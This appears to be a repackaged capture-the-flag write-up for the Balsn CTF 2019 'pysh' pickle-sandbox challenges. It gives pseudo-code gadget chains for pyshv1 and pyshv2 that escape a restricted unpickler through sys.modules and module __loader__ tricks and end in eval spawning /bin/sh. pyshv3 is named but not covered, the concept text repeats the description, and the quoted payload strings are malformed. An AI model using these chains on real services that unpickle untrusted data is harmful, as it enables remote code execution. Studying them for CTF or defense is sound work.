# pyshv1, pyshv2, pyshv3 - misc

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-35E2DAABDDAEE82C`
> Repository: pwning/public-writeup
> Original path: balsnctf2019/pysh/readme.md
> Source: https://github.com/pwning/public-writeup/blob/f335f8e27289ab8cc74a0bb76006b4c852e37af5/balsnctf2019/pysh/readme.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Balsnctf 2019
**Difficulty:** 

## Description

The pickle "language" lets us set any dictionary key, and write to any object attribute, but does not provide a way to read dictionary keys or attributes. It also lets us call any function that we can get a reference to. In evil pickle attacks, the usual approach is to get a reference to builtins.eval and then call that to execute arbitrary code. However, pysh's secure unpickler only lets us access objects from specific modules, blocking that attack.

## Concept

The pickle "language" lets us set any dictionary key, and write to any object attribute, but does not provide a way to read dictionary keys or attributes. It also lets us call any function that we can get a reference to. In evil pickle attacks, the usual approach is to get a reference to builtins.eval and then call that to execute arbitrary code. However, pysh's secure unpickler only lets us access objects from specific modules, blocking that attack.

## Objective

Reproduce the documented solution for pyshv1, pyshv2, pyshv3 - misc and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- pyshv1
- pyshv2

## Tools

python

## Phases

### analysis: pyshv1

This unpickler gave us access to the sys module. We use this to get a reference to sys.modules. We can then set sys.modules['sys'] to any object in order to access its attributes. This allows us to perform the following chain of operations: See exploit1.py for the code.

Documented artifact:
obj0 = sys.modules
obj0['sys'] = sys.modules
# now that sys.modules['sys'] = sys.modules,
# accessing globals in "sys" results in getting attributes of that dictionary
obj0['sys'] = sys.__getitem__('builtins')
# now sys.modules['sys'] = sys.__builtins__
sys.__getattribute__('eval')("__import__('os').system('/bin/sh'))

### analysis: pyshv2

This unpickler only lets us access the private structs module, which is a totally empty module! However, we can abuse built-in attributes of modules with the following sequence:

Documented artifact:
structs.__loader__.__dict__ = structs.__dict__
# modifying structs.__loader__'s attributes now modifies structs attributes too
# the BUILD opcode copies all key/value pairs from a dict to the attributes of an object
BUILD(structs.__loader__, structs.__builtins__)
# now structs contains all the elements of builtins
structs.eval("__import__('os').system('/bin/sh'))

## Source

- Repository: `pwning/public-writeup`
- Path: `balsnctf2019/pysh/readme.md`
- Commit: `f335f8e27289ab8cc74a0bb76006b4c852e37af5`
- URL: https://github.com/pwning/public-writeup/blob/f335f8e27289ab8cc74a0bb76006b4c852e37af5/balsnctf2019/pysh/readme.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
